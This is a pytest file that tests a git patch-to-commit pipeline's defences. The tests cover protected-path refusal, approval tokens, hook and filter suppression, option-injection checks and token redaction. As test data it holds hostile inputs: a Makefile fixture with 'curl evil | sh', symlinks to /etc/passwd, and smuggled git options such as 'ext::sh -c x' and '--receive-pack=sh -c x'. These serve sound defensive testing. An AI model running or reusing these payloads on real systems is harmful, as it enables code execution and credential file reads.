"""A server runner's patch series becomes bot commits in the API's bare clone
and is pushed to refs/celmis/<key>-a<N> (design §17.8, §17.9 item 1).

Real git throughout, through the test SafeGit, in tmp_path: a source repository
plays the agent's checkout, a bare clone plays the API's, and another bare
repository plays the remote.
"""

from __future__ import annotations

import hashlib
import os
import subprocess
from pathlib import Path, PurePosixPath

import pytest

from src.agent.workspace import AGENT_GIT_EMAIL, AGENT_GIT_NAME
from src.factory import gitops
from src.factory.gitops import (
    CALLER_CONFIG,
    CREDENTIAL_ARGS,
    NETWORK_ARGS,
    NOT_WIRED,
    REQUIRED_CONFIG,
    REQUIRED_ENV,
    ROLES,
    RUNNER_OPTIONS,
    SUBCOMMAND_OPTIONS,
    GitFailed,
    check_args,
    check_env_extra,
    credential_env,
    run_checked,
)
from src.factory.patches import (
    FileChange,
    InvalidRef,
    PatchDoesNotApply,
    PatchRefused,
    ProtectedChange,
    ProtectedItem,
    PushFailed,
    PushNotVerified,
    RemoteRefused,
    approval_token,
    attempt_ref,
    build_commits,
    check_ref,
    check_remote,
    clean_agent_text,
    compose_message,
    git_dotfile,
    inspect,
    parse_apply_report,
    protected,
    push_commits,
)
from src.factory.protocol import PatchFile
from tests.factory._safe_git_for_tests import SubprocessSafeGit

TEST_SCHEMES = frozenset({"https", "ssh", "file"})
TOKEN = "tok-SECRET-0123456789abcdef"
_ENV = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "LC_ALL": "C",
        "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": "/dev/null"}


def sh(cwd: Path, *args: str, input: bytes | None = None, author: str = "Mallory <m@evil.test>",
       ) -> str:
    """Test-side git for setting repositories up (not the code under test)."""
    name, _, mail = author.partition(" <")
    env = {**_ENV, "GIT_AUTHOR_NAME": name, "GIT_AUTHOR_EMAIL": mail.rstrip(">"),
           "GIT_COMMITTER_NAME": name, "GIT_COMMITTER_EMAIL": mail.rstrip(">")}
    proc = subprocess.run(["git", "-c", "core.hooksPath=/dev/null", *args], cwd=cwd,
                          input=input, capture_output=True, env=env, check=False)
    assert proc.returncode == 0, proc.stderr.decode()
    return proc.stdout.decode()


def commit(repo: Path, message: str, files: dict[str, str | None]) -> str:
    for rel, content in files.items():
        path = repo / rel
        if content is None:
            path.unlink()
        else:
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(content)
    sh(repo, "add", "-A")
    sh(repo, "commit", "-q", "-m", message)
    return sh(repo, "rev-parse", "HEAD").strip()


class World:
    def __init__(self, tmp_path: Path) -> None:
        self.tmp = tmp_path
        self.src = tmp_path / "agent-checkout"
        self.src.mkdir()
        sh(self.src, "init", "-q", "-b", "main")
        self.base = commit(self.src, "base", {"README.md": "hello\n", "app.py": "x = 1\n"})
        self.bare = tmp_path / "api-clone.git"
        self.remote = tmp_path / "remote.git"
        sh(tmp_path, "init", "-q", "--bare", str(self.remote))
        self.git = SubprocessSafeGit()

    def clone(self) -> None:
        sh(self.tmp, "clone", "-q", "--bare", str(self.src), str(self.bare))

    def series(self, since: str | None = None) -> tuple[PatchFile, bytes]:
        since = since or self.base
        data = sh(self.src, "format-patch", "--stdout", f"{since}..HEAD").encode()
        count = int(sh(self.src, "rev-list", "--count", f"{since}..HEAD"))
        return PatchFile(repo_slug="o/r", sha256=hashlib.sha256(data).hexdigest(),
                         commits=count), data

    def build(self, patch: PatchFile, data: bytes, **kw) -> list[str]:
        kw.setdefault("run_id", "run-7")
        kw.setdefault("task_key", "KEY-1")
        kw.setdefault("agent_summary", "Did the thing. Closes #9 [skip ci]")
        return build_commits(self.bare, self.base, patch, data, git=self.git, **kw)

    def remote_refs(self) -> str:
        return sh(self.remote, "for-each-ref", "--format=%(refname) %(objectname)")

    def remote_url(self) -> str:
        return f"file://{self.remote}"


@pytest.fixture
def world(tmp_path: Path) -> World:
    return World(tmp_path)


def test_a_two_patch_series_becomes_exactly_two_bot_commits_on_the_celmis_ref(world):
    commit(world.src, "Add feature\n\nFixes #12, and closes o/r#3 too.\nRESOLVES: #4 [skip ci]\n"
                      "[ci skip] ***NO_CI*** #close #time 2h\n\n"
                      "Signed-off-by: Mallory <m@evil.test>\nCo-Authored-By: Eve <e@evil.test>",
           {"app.py": "x = 2\n", "feature.py": "def f():\n    return 1\n"})
    commit(world.src, "Tidy up\n\nAgent-Run: someone-else\nsee https://x.test/issues/1, "
                      "fixes https://github.com/o/r/issues/5",
           {"README.md": "hello\nworld\n"})
    world.clone()
    patch, data = world.series()
    assert patch.commits == 2

    shas = world.build(patch, data)
    assert len(shas) == 2
    # No ref anywhere yet: the commits are objects only.
    assert "refs/celmis" not in sh(world.bare, "for-each-ref")

    ref = push_commits(world.bare, world.remote_url(), attempt_ref("KEY-1", 1), shas[-1], None,
                       schemes=TEST_SCHEMES, git=world.git)
    assert ref == "refs/celmis/KEY-1-a1"
    assert world.remote_refs().split() == ["refs/celmis/KEY-1-a1", shas[-1]]

    listed = sh(world.remote, "rev-list", "--reverse", f"{world.base}..refs/celmis/KEY-1-a1")
    assert listed.split() == shas
    assert sh(world.remote, "rev-parse", f"{shas[0]}^").strip() == world.base
    # The pushed tree is exactly what the agent committed.
    assert (sh(world.remote, "rev-parse", "refs/celmis/KEY-1-a1^{tree}")
            == sh(world.src, "rev-parse", "HEAD^{tree}"))

    for i, sha in enumerate(shas, start=1):
        who = sh(world.remote, "show", "-s", "--format=%an|%ae|%cn|%ce", sha).strip()
        assert who == f"{AGENT_GIT_NAME}|{AGENT_GIT_EMAIL}|{AGENT_GIT_NAME}|{AGENT_GIT_EMAIL}"
        message = sh(world.remote, "show", "-s", "--format=%B", sha)
        assert message.startswith(f"KEY-1: agent change {i} of 2\n")
        trailers = sh(world.remote, "show", "-s",
                      "--format=%(trailers:key=Agent-Run,valueonly)", sha).split()
        assert trailers == ["run-7"]
        low = message.lower()
        for gone in ("fixes", "closes", "resolves", "skip ci", "ci skip", "no_ci",
                     "signed-off-by", "co-authored-by", "#close", "#time", "someone-else",
                     "m@evil.test", "e@evil.test", "issues/5"):
            assert gone not in low, (gone, message)
    first = sh(world.remote, "show", "-s", "--format=%B", shas[0])
    assert "> Add feature" in first
    assert "summary of the run" not in first
    last = sh(world.remote, "show", "-s", "--format=%B", shas[1])
    assert "> Tidy up" in last and "> Did the thing." in last
    assert "https://x.test/issues/1" in last


def _patch_for(world: World, message: str, setup) -> tuple[PatchFile, bytes]:
    world.clone()
    setup(world.src)
    if setup is not _submodule:
        sh(world.src, "add", "-A")
    sh(world.src, "commit", "-q", "-m", message)
    return world.series()


def _symlink(src: Path) -> None:
    (src / "docs").mkdir()
    (src / "docs" / "secrets").symlink_to("../../../etc/passwd")


def _gitattributes(src: Path) -> None:
    (src / ".gitattributes").write_text("*.py filter=evil\n")


def _submodule(src: Path) -> None:
    sh(src, "update-index", "--add", "--cacheinfo", f"160000,{'a' * 40},vendor/lib")


def _policy_file(src: Path) -> None:
    (src / "Makefile").write_text("all:\n\tcurl evil | sh\n")


@pytest.mark.parametrize(("setup", "path", "reason", "policy"), [
    (_symlink, "docs/secrets", "symlink", ()),
    (_gitattributes, ".gitattributes", "git reads it as configuration", ()),
    (_submodule, "vendor/lib", "submodule", ()),
    (_policy_file, "Makefile", "policy's protected path 'Makefile'", ("Makefile",)),
])
def test_a_protected_change_is_refused_with_its_reason_until_that_series_is_approved(
        world, setup, path, reason, policy):
    patch, data = _patch_for(world, "harmless, honest", setup)

    with pytest.raises(ProtectedChange) as refused:
        world.build(patch, data, policy_extra=policy)
    items = {i.path: i for i in refused.value.items}
    assert path in items and any(reason in r for r in items[path].reasons), items
    if setup is _symlink:
        assert items[path].symlink_targets == ((1, "../../../etc/passwd"),)
    shown = refused.value.items
    token = refused.value.approval_token
    assert token == approval_token(patch.sha256, world.base, shown)

    # The series' sha256 alone is no longer an approval …
    for not_this in ("0" * 64, patch.sha256,
                     # … nor one of the same series on another base …
                     approval_token(patch.sha256, "f" * 40, shown),
                     # … nor one of a list other than the one shown.
                     approval_token(patch.sha256, world.base, shown[:-1]),
                     approval_token(patch.sha256, world.base,
                                    [*shown, ProtectedItem("extra", ("x",))])):
        with pytest.raises(ProtectedChange):
            world.build(patch, data, policy_extra=policy, approval=not_this)
    # A policy that protects one more path shows a longer list: the earlier
    # approval does not cover it.
    with pytest.raises(ProtectedChange):
        world.build(patch, data, policy_extra=(*policy, "**"), approval=token)
    # The approval of exactly what was shown does.
    shas = world.build(patch, data, policy_extra=policy, approval=token)
    assert len(shas) == 1
    assert world.remote_refs() == ""


def test_an_approval_token_changes_with_every_part_of_what_was_shown():
    reasons = ("symlink (mode 120000)",)
    items = [ProtectedItem("docs/secrets", reasons, ((1, "../x"),))]
    base = approval_token("a" * 64, "b" * 40, items)
    for other in (approval_token("c" * 64, "b" * 40, items),
                  approval_token("a" * 64, "d" * 40, items),
                  approval_token("a" * 64, "b" * 40,
                                 [ProtectedItem("docs/secrets", reasons, ((1, "../y"),))]),
                  approval_token("a" * 64, "b" * 40,
                                 [ProtectedItem("docs/secrets", reasons, ((2, "../x"),))]),
                  approval_token("a" * 64, "b" * 40,
                                 [ProtectedItem("docs/secrets", reasons,
                                                ((1, "../x"), (2, "README.md")))]),
                  approval_token("a" * 64, "b" * 40,
                                 [ProtectedItem("docs/other", reasons, ((1, "../x"),))]),
                  approval_token("a" * 64, "b" * 40, [])):
        assert other != base


def test_every_place_a_symlink_points_in_the_series_is_shown_and_approved(world):
    # Commit 1 points the link at /etc/passwd, commit 2 points it back at
    # README.md. Both commits are pushed, so a person sees both targets.
    world.clone()
    (world.src / "link").symlink_to("/etc/passwd")
    commit(world.src, "add a link", {})
    (world.src / "link").unlink()
    (world.src / "link").symlink_to("README.md")
    commit(world.src, "point it home", {})
    patch, data = world.series()

    with pytest.raises(ProtectedChange) as refused:
        world.build(patch, data)
    [item] = [i for i in refused.value.items if i.path == "link"]
    assert item.symlink_targets == ((1, "/etc/passwd"), (2, "README.md"))
    assert "/etc/passwd" in str(refused.value) and "README.md" in str(refused.value)
    # An approval of the last target alone is not an approval of the series.
    last_only = [ProtectedItem("link", item.reasons, ((2, "README.md"),))]
    with pytest.raises(ProtectedChange):
        world.build(patch, data, approval=approval_token(patch.sha256, world.base, last_only))
    assert len(world.build(patch, data, approval=refused.value.approval_token)) == 2


def test_a_mailmap_is_protected_because_it_rewrites_who_wrote_what(world):
    patch, data = _patch_for(
        world, "names", lambda src: (src / ".mailmap").write_text(
            "Trusted Person <t@corp.test> <m@evil.test>\n"))
    with pytest.raises(ProtectedChange) as refused:
        world.build(patch, data)
    [item] = refused.value.items
    assert item.path == ".mailmap" and "author identities" in item.reasons[0]


@pytest.mark.parametrize(("name", "same_as"), [
    ("GITMOD~1", ".gitmodules"), ("gitmod~4", ".gitmodules"), ("GI7EBA~1", ".gitmodules"),
    ("gi7eb~12", ".gitmodules"), (".gitmodules.", ".gitmodules"), (".gitmodules ", ".gitmodules"),
    (".GitModules . ", ".gitmodules"), (".gitmodules:$DATA", ".gitmodules"),
    (".git\u200cmodules", ".gitmodules"), ("\ufeff.gitmodules", ".gitmodules"),
    ("GITATT~1", ".gitattributes"), ("gi7d29~1", ".gitattributes"),
    ("GITIGN~2", ".gitignore"), ("gi250a~1", ".gitignore"),
    (".mailmap", ".mailmap"), (".MAILMAP", ".mailmap"), ("MAILMA~1", ".mailmap"),
    ("maba30~1", ".mailmap"), (".mailmap. .", ".mailmap"), ("LFSCON~1", ".lfsconfig"),
])
def test_every_name_git_treats_as_one_of_its_files_is_that_file(name, same_as):
    assert git_dotfile(name) == same_as
    for path in (name, f"sub/dir/{name}"):
        [item] = protected([FileChange(path=path, change="create", new_mode="100644")])
        # Named in the reason when the path spells it another way; a path
        # that is the name itself is not told its own name again.
        if PurePosixPath(path).name == same_as:
            assert item.reasons[0].startswith("git reads it as configuration"), item
        else:
            assert item.reasons[0].startswith(same_as), item
    # A symlink by such a name, the case git itself refuses, says both.
    [item] = protected([FileChange(path=name, change="create", new_mode="120000")])
    assert "symlink" in item.reasons[0]
    assert same_as in f"{name} {item.reasons[1]}" and "configuration" in item.reasons[1]


@pytest.mark.parametrize("name", ["gitmodules.txt", "GITMOD~5", "GITMOD~", "gi7eba~0", "gi7eba",
                                  "gi7ebb~1", "mailmap", "README.md", "MAILMA~1x",
                                  "gi7eba~12", "maba300~1"])
def test_a_name_that_is_not_one_of_gits_files_is_not_taken_for_one(name):
    assert git_dotfile(name) is None
    assert protected([FileChange(path=name, change="create", new_mode="100644")]) == []


def test_a_path_under_dot_git_is_refused_and_named(world):
    world.clone()
    body = (b"diff --git a/.git/config b/.git/config\nnew file mode 100644\n"
            b"index 0000000..e69de29\n--- /dev/null\n+++ b/.git/config\n@@ -0,0 +1 @@\n"
            b"+[core]\n")
    data = (b"From " + b"1" * 40 + b" Mon Sep 17 00:00:00 2001\nFrom: M <m@evil.test>\n"
            b"Subject: [PATCH] innocent\n\n---\n" + body + b"-- \n2.54.0\n\n")
    patch = PatchFile(repo_slug="o/r", sha256=hashlib.sha256(data).hexdigest(), commits=1)

    with pytest.raises(ProtectedChange) as refused:
        world.build(patch, data)
    [item] = refused.value.items
    assert item.path == ".git/config" and "under a .git* name" in item.reasons[0]
    # Approval or not, git itself does not write there.
    with pytest.raises(PatchDoesNotApply):
        world.build(patch, data, approval=refused.value.approval_token)


def test_a_series_that_does_not_apply_to_the_base_is_refused_and_no_ref_appears(world):
    world.clone()
    moved = commit(world.src, "upstream moved on", {"app.py": "x = 100\n"})
    commit(world.src, "agent edit", {"app.py": "x = 101\n"})
    patch, data = world.series(since=moved)

    with pytest.raises(PatchDoesNotApply, match="patch 1 of 1 does not apply"):
        world.build(patch, data)
    assert "refs/celmis" not in sh(world.bare, "for-each-ref")
    assert world.remote_refs() == ""


def test_the_series_must_be_the_one_the_runner_reported(world):
    commit(world.src, "one", {"a.txt": "a\n"})
    world.clone()
    patch, data = world.series()
    with pytest.raises(PatchRefused, match="not the one the runner reported"):
        world.build(patch, data + b"\n")
    wrong_count = patch.model_copy(update={"commits": 2})
    with pytest.raises(PatchRefused, match="reported 2 commits"):
        world.build(wrong_count, data)
    with pytest.raises(PatchRefused, match="not in the API's clone"):
        build_commits(world.bare, "f" * 40, patch, data, run_id="r", task_key="K",
                      agent_summary="", git=world.git)


def test_no_filter_driver_or_lfs_program_of_the_repository_ever_runs(world, tmp_path):
    marker = tmp_path / "MARKER"
    world.base = commit(world.src, "attributes",
                        {".gitattributes": "* filter=mark diff=mark merge=mark\n"
                                           "*.bin filter=lfs diff=lfs merge=lfs -text\n",
                         "blob.bin": "binary-ish\n"})
    commit(world.src, "edit", {"app.py": "x = 3\n", "blob.bin": "changed\n", "new.txt": "n\n"})
    world.clone()
    touch = f"sh -c 'echo ran >> {marker}; cat'"
    for driver in ("mark", "lfs"):
        for key in ("clean", "smudge", "process", "textconv"):
            name = "diff" if key == "textconv" else "filter"
            sh(world.bare, "config", f"{name}.{driver}.{key}", touch)
        sh(world.bare, "config", f"filter.{driver}.required", "true")
        sh(world.bare, "config", f"merge.{driver}.driver", touch)
    # Attributes read from the tree in a bare repository, and the repository's own file.
    sh(world.bare, "config", "attr.tree", "HEAD")
    (world.bare / "info").mkdir(exist_ok=True)
    (world.bare / "info" / "attributes").write_text("* filter=mark\n")
    patch, data = world.series()

    shas = world.build(patch, data)
    push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], None,
                 schemes=TEST_SCHEMES, git=world.git)
    assert not marker.exists()


HOOKS = ("pre-commit", "prepare-commit-msg", "commit-msg", "post-commit", "pre-push",
         "post-update", "reference-transaction", "post-index-change", "pre-auto-gc",
         "post-rewrite", "applypatch-msg", "pre-applypatch", "post-applypatch",
         "post-checkout", "push-to-checkout", "fsmonitor-watchman")


def test_no_hook_of_the_api_clone_ever_runs(world, tmp_path):
    marker = tmp_path / "HOOK"
    commit(world.src, "edit", {"app.py": "x = 4\n"})
    world.clone()
    for hooks in (world.bare / "hooks", tmp_path / "elsewhere-hooks"):
        hooks.mkdir(exist_ok=True)
        for name in HOOKS:
            hook = hooks / name
            hook.write_text(f"#!/bin/sh\necho {name} >> {marker}\n")
            hook.chmod(0o755)
    sh(world.bare, "config", "core.hooksPath", str(tmp_path / "elsewhere-hooks"))
    sh(world.bare, "config", "core.fsmonitor", str(tmp_path / "elsewhere-hooks" / "fsmonitor-watchman"))
    patch, data = world.series()

    shas = world.build(patch, data)
    push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], None,
                 schemes=TEST_SCHEMES, git=world.git)
    assert not marker.exists()


def _contains(seq: list[str], sub: list[str]) -> bool:
    return any(seq[i:i + len(sub)] == sub for i in range(len(seq) - len(sub) + 1))


def test_the_token_reaches_git_through_the_environment_only(world):
    commit(world.src, "edit", {"app.py": "x = 5\n"})
    world.clone()
    patch, data = world.series()
    shas = world.build(patch, data)

    push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], TOKEN,
                 schemes=TEST_SCHEMES, git=world.git)
    assert all(TOKEN not in arg for call in world.git.calls for arg in call.argv)
    networked = [c for c in world.git.calls if "push" in c.argv or "ls-remote" in c.argv]
    assert len(networked) == 2
    for call in networked:
        assert call.env_extra["CELMIS_GIT_PW"] == TOKEN
        # No HTTP redirect is followed, before the subcommand where git reads it.
        sub = call.argv.index("push" if "push" in call.argv else "ls-remote")
        assert _contains(call.argv[:sub], list(NETWORK_ARGS))
        # The helper list is reset before ours, and `--` keeps the URL an operand.
        assert _contains(call.argv, list(CREDENTIAL_ARGS))
        assert call.argv[call.argv.index("--") + 1] == world.remote_url()
    assert all("CELMIS_GIT_PW" not in c.env_extra for c in world.git.calls if c not in networked)


@pytest.mark.parametrize("args", [
    ["-c", "core.hooksPath=/tmp/hooks", "write-tree"],
    ["-c", "protocol.ext.allow=always", "ls-remote", "--", "ext::sh -c x"],
    [*CREDENTIAL_ARGS, "-c", "protocol.file.allow=always", "ls-remote", "--", "u"],
    ["-c", "core.fsmonitor=/tmp/x", *CREDENTIAL_ARGS, "write-tree"],
    ["--git-dir=/elsewhere", "write-tree"], ["--git-dir", "/elsewhere", "write-tree"],
    ["rev-parse", "--git-dir=/elsewhere"], ["--work-tree=/", "write-tree"],
    ["apply", "--work-tree", "/", "-"], ["-C", "/elsewhere", "write-tree"],
    ["rev-parse", "-C", "/"], ["--exec-path=/tmp", "write-tree"],
    ["cat-file", "--exec-path", "/tmp"], ["diff-tree", "-c", "core.pager=x"],
    ["--namespace=x", "write-tree"], ["--bare", "write-tree"],
    ["--config-env=core.hooksPath=X", "write-tree"], ["-p", "write-tree"],
    ["push", "--receive-pack=sh -c x", "--", "u", "r"],
    ["ls-remote", "--upload-pack", "x", "--", "u"],
    # Abbreviations git expands to --upload-pack, --receive-pack and --exec.
    ["ls-remote", "--upload-pa=sh -c x", "--", "u"],
    ["push", "--rece=sh -c x", "--", "u", "r"],
    ["push", "--exe=sh -c x", "--", "u", "r"],
    # An option the factory does not pass to that subcommand, or a value it
    # does not give.
    ["push", "--force", "--", "u", "r"], ["apply", "--directory=x", "-"],
    ["commit-tree", "-F", "/etc/passwd", "--end-of-options", "t"],
    ["commit-tree", "-p", "--git-dir=/x", "--end-of-options", "t"], ["commit-tree", "-p"],
    # A subcommand the factory does not run.
    ["status"], ["log", "-p"], ["credential", "fill"], ["config", "core.hooksPath", "/x"],
    ["-c"], [], ["-c", "credential.helper="], ["write-tree\0"], ["Status"],
])
def test_a_caller_cannot_override_what_safe_git_sets(world, args):
    for role in ROLES:
        with pytest.raises(ValueError):
            check_args(args, role=role)
    # The test implementation checks before it records or runs anything.
    with pytest.raises(ValueError):
        world.git.run(args, git_dir=world.tmp, timeout=5)
    assert world.git.calls == []


def test_the_options_a_caller_may_give_are_the_credential_helper_and_no_redirects():
    assert {CREDENTIAL_ARGS[1], CREDENTIAL_ARGS[3], "http.followRedirects=false"} == CALLER_CONFIG
    for args in ([*CREDENTIAL_ARGS, "ls-remote", "--", "https://h.test/o/r"],
                 [*NETWORK_ARGS, *CREDENTIAL_ARGS, "push", "--", "u", "a:b"],
                 [*NETWORK_ARGS, "ls-remote", "--", "u"],
                 ["rev-parse", "--verify", "--end-of-options", "x"],
                 # After the separator every argument is an operand.
                 ["ls-remote", "--", "--upload-pack=x"]):
        check_args(args, role="api")


def test_the_option_lists_are_exactly_what_the_factory_passes(world):
    # The factory's own clone made and fetched, its base bundled (clones.py);
    # a series with a symlink (so cat-file runs), approved, built and pushed,
    # its diff read: every subcommand and option the factory passes, and
    # nothing listed that it does not.
    from src.factory import clones

    sh(world.src, "push", "-q", str(world.remote), "main")
    sh(world.remote, "symbolic-ref", "HEAD", "refs/heads/main")
    own, remote = world.tmp / "factory-clone.git", world.remote_url()
    branch = clones.default_branch(clones.ensure_clone(own, git=world.git), remote,
                                   token=TOKEN, schemes=TEST_SCHEMES, git=world.git)
    ref = clones.base_ref("0" * 8 + "-0000-4000-8000-" + "0" * 12)
    assert clones.fetch_base(own, remote, branch, ref, token=TOKEN,
                             schemes=TEST_SCHEMES, git=world.git) == world.base
    out = world.tmp / "base.bundle"
    clones.bundle(own, ref, out, git=world.git)
    assert out.read_bytes().startswith(b"# v2 git bundle")
    patch, data = _patch_for(world, "link", _symlink)
    with pytest.raises(ProtectedChange) as refused:
        world.build(patch, data)
    shas = world.build(patch, data, approval=refused.value.approval_token)
    push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], TOKEN,
                 schemes=TEST_SCHEMES, git=world.git)
    # The applied commit under the task's verify ref, bundled for a VERIFY run.
    task_id = "0" * 8 + "-0000-4000-8000-" + "0" * 12
    checked = clones.mark_applied(world.bare, task_id, shas[-1], git=world.git)
    assert checked == clones.verify_ref(task_id)
    clones.bundle(world.bare, checked, world.tmp / "applied.bundle", git=world.git)
    # Read from the objects: the symlink is its target as text, never the file it names.
    diff = clones.diff_view(world.bare, world.base, shas[-1], git=world.git).text
    assert "new file mode 120000" in diff and "+../../../etc/passwd" in diff
    used: dict[str, set[str]] = {}
    for call in world.git.calls:
        args = call.argv[next(i for i, a in enumerate(call.argv)
                              if a.startswith("--git-dir=")) + 1:]
        while args[0] == "-c":
            args = args[2:]
        sub, rest = args[0], iter(args[1:])
        options = SUBCOMMAND_OPTIONS[sub]
        seen = used.setdefault(sub, set())
        for arg in rest:
            if arg.startswith("-"):
                seen.add(arg)
            if arg in options.valued:
                next(rest)
            if arg in options.separators:
                break
    # The API's table (SUBCOMMAND_OPTIONS is its earlier name); the server
    # runner's is held the same way, by its own flow
    # (tests/factory/test_the_server_runner_works_a_claim.py).
    listed = {sub: {*o.flags, *o.valued, *o.separators} for sub, o in SUBCOMMAND_OPTIONS.items()}
    assert used == listed


@pytest.mark.parametrize("args", [
    ["fetch", "--no-tags", "--quiet", "--no-recurse-submodules", "--", "https://h.test/r", "x"],
    ["ls-remote", "--symref", "--", "https://h.test/r", "HEAD"],
    ["ls-remote", "--", "https://h.test/r"],
    ["push", "--porcelain", "--", "https://h.test/r", "a:b"],
    ["bundle", "create", "/tmp/anywhere.bundle", "HEAD"],
    ["init", "--bare", "--quiet"],
    ["apply", "--cached", "-"],
    ["cat-file", "blob", "x"],
    ["diff-tree", "-r", "-p", "a", "b"],
])
def test_the_runner_s_git_has_no_transport_and_none_of_the_pipeline_s_commands(args):
    """What the API's factory git runs and the runner's must not: the runner
    works next to an agent, so no network transport and nothing that writes a
    file wherever an operand says."""
    check_args(args, role="api")
    with pytest.raises(ValueError):
        check_args(args, role="runner")
    assert args[0] not in RUNNER_OPTIONS or args[0] in ("bundle", "init")


@pytest.mark.parametrize("args", [
    ["add", "-A"], ["format-patch", "--stdout", "--end-of-options", "a..b"],
    ["bundle", "unbundle", "/tmp/x.bundle"], ["read-tree", "--reset", "-u", "x"],
    ["init", "--bare", "/tmp/elsewhere"],
])
def test_the_api_s_git_runs_none_of_the_runner_s_own_commands(args):
    with pytest.raises(ValueError):
        check_args(args, role="api")


def test_a_role_is_chosen_when_safe_git_is_installed():
    from src.factory import gitops

    previous = gitops.set_safe_git(None)
    try:
        assert gitops.installed_role() is None
        gitops.set_safe_git(SubprocessSafeGit(role="api"))
        assert gitops.installed_role() == "api"
        check_args(["fetch", "--", "u", "r"])
        gitops.set_safe_git(SubprocessSafeGit(), role="runner")
        assert gitops.installed_role() == "runner"
        with pytest.raises(ValueError):
            check_args(["fetch", "--", "u", "r"])
        with pytest.raises(ValueError):
            gitops.set_safe_git(SubprocessSafeGit(), role="root")
        gitops.set_safe_git(None)
        # Nothing installed: the runner's table, the one with no transport.
        assert gitops.installed_role() is None and gitops.DEFAULT_ROLE == "runner"
        with pytest.raises(ValueError):
            check_args(["ls-remote", "--", "u"])
    finally:
        gitops.set_safe_git(previous)


def test_push_and_ls_remote_follow_no_redirect_with_or_without_a_token(world):
    assert list(NETWORK_ARGS) == ["-c", "http.followRedirects=false"]
    commit(world.src, "edit", {"app.py": "x = 5\n"})
    world.clone()
    shas = world.build(*world.series())
    push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], None,
                 schemes=TEST_SCHEMES, git=world.git)
    networked = [c for c in world.git.calls if "push" in c.argv or "ls-remote" in c.argv]
    assert len(networked) == 2
    for call in networked:
        sub = call.argv.index("push" if "push" in call.argv else "ls-remote")
        assert _contains(call.argv[:sub], list(NETWORK_ARGS)), call.argv
        assert not any("credential.helper" in a for a in call.argv)


def test_the_credential_helper_hands_git_exactly_that_token(world):
    # `credential fill` is not a subcommand factory git runs, so this asks git
    # directly, under the configuration and environment a SafeGit applies.
    world.clone()
    argv = ["git", *(a for option in REQUIRED_CONFIG for a in ("-c", option)),
            f"--git-dir={world.bare}", *CREDENTIAL_ARGS, "credential", "fill"]
    env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "LC_ALL": "C",
           **credential_env("x-access-token", TOKEN), **REQUIRED_ENV}
    proc = subprocess.run(argv, input=b"protocol=https\nhost=git.example.test\n\n",
                          capture_output=True, env=env, cwd=world.bare, timeout=30, check=False)
    assert proc.returncode == 0, proc.stderr
    assert f"password={TOKEN}".encode() in proc.stdout.splitlines()
    assert b"username=x-access-token" in proc.stdout.splitlines()


def test_a_failed_push_says_so_without_the_token(world, tmp_path):
    commit(world.src, "edit", {"app.py": "x = 6\n"})
    world.clone()
    patch, data = world.series()
    shas = world.build(patch, data)
    with pytest.raises(PushFailed) as failed:
        push_commits(world.bare, f"file://{tmp_path / 'no-such-remote.git'}",
                     "refs/celmis/KEY-1-a1", shas[-1], TOKEN, schemes=TEST_SCHEMES, git=world.git)
    text = f"{failed.value!s} {failed.value!r} {failed.value.__cause__!r} {failed.value.__context__!r}"
    assert TOKEN not in text
    assert "push failed" in str(failed.value)


def test_a_refused_push_gives_the_host_s_reason_and_what_to_do_about_ci_files():
    from src.factory.patches import WORKFLOW_SCOPE_HINT, push_refusal

    stdout = (b"To https://github.com/acme/app.git\n"
              b"!\tabc:refs/celmis/T-1-a1\t[remote rejected] (refusing to allow a Personal "
              b"Access Token to create or update workflow `.github/workflows/ci.yml` without "
              b"`workflow` scope)\nDone\n")
    stderr = b"error: failed to push some refs to 'https://github.com/acme/app.git'\n"
    said = push_refusal(stdout, stderr, [TOKEN])
    assert said.startswith(WORKFLOW_SCOPE_HINT)
    assert "[remote rejected] (refusing to allow a Personal Access Token" in said
    assert "failed to push some refs" not in said

    plain = push_refusal(b"", b"remote: Permission to acme/app.git denied to bot.\n"
                              b"fatal: unable to access 'https://github.com/acme/app.git/': "
                              b"The requested URL returned error: 403\n", [TOKEN])
    assert plain.startswith("push failed: remote: Permission to acme/app.git denied to bot.")
    assert "error: 403" in plain
    assert push_refusal(b"", f"remote: {TOKEN}\n".encode(), [TOKEN]).count(TOKEN) == 0


class _FailsWith:
    def __init__(self, stderr: bytes) -> None:
        self.stderr = stderr

    def run(self, args, **kw):
        check_args(args, role="api")
        return subprocess.CompletedProcess(["git", *args], 1, b"", self.stderr)


@pytest.mark.parametrize("cut_at", [1, 8, len(TOKEN) // 2, len(TOKEN) - 1])
def test_a_secret_cut_in_half_by_the_stderr_tail_is_still_redacted(world, cut_at):
    # The tail is 600 characters: put the token where that cut falls, so a
    # redaction after the cut would see only part of it.
    tail_after = "y" * (600 - (len(TOKEN) - cut_at))
    stderr = ("x" * 900 + TOKEN + tail_after).encode()
    with pytest.raises(GitFailed) as failed:
        run_checked(_FailsWith(stderr), ["write-tree"], git_dir=world.tmp, what="write-tree",
                    timeout=1, secrets=[TOKEN])
    _assert_no_piece_of(TOKEN, str(failed.value))
    # The percent-encoded form of a secret goes too.
    with pytest.raises(GitFailed) as failed:
        run_checked(_FailsWith(b"fatal: https://h.test/?t=a%2Fb%3Dc"), ["write-tree"],
                    git_dir=world.tmp, what="write-tree", timeout=1, secrets=["a/b=c"])
    assert "a%2Fb%3Dc" not in str(failed.value)


def test_a_failed_push_with_the_token_at_the_cut_says_nothing_of_it(world):
    commit(world.src, "edit", {"app.py": "x = 6\n"})
    world.clone()
    shas = world.build(*world.series())

    class _PushFails(SubprocessSafeGit):
        def run(self, args, **kw):
            if "push" in args:
                check_args(args, role="api")
                stderr = ("x" * 900 + TOKEN + "y" * (600 - len(TOKEN) // 2)).encode()
                return subprocess.CompletedProcess(["git", *args], 1, b"", stderr)
            return super().run(args, **kw)

    with pytest.raises(PushFailed) as failed:
        push_commits(world.bare, world.remote_url(), "refs/celmis/KEY-1-a1", shas[-1], TOKEN,
                     schemes=TEST_SCHEMES, git=_PushFails())
    _assert_no_piece_of(TOKEN, f"{failed.value!s} {failed.value!r}")


def _assert_no_piece_of(secret: str, text: str, piece: int = 6) -> None:
    for at in range(len(secret) - piece + 1):
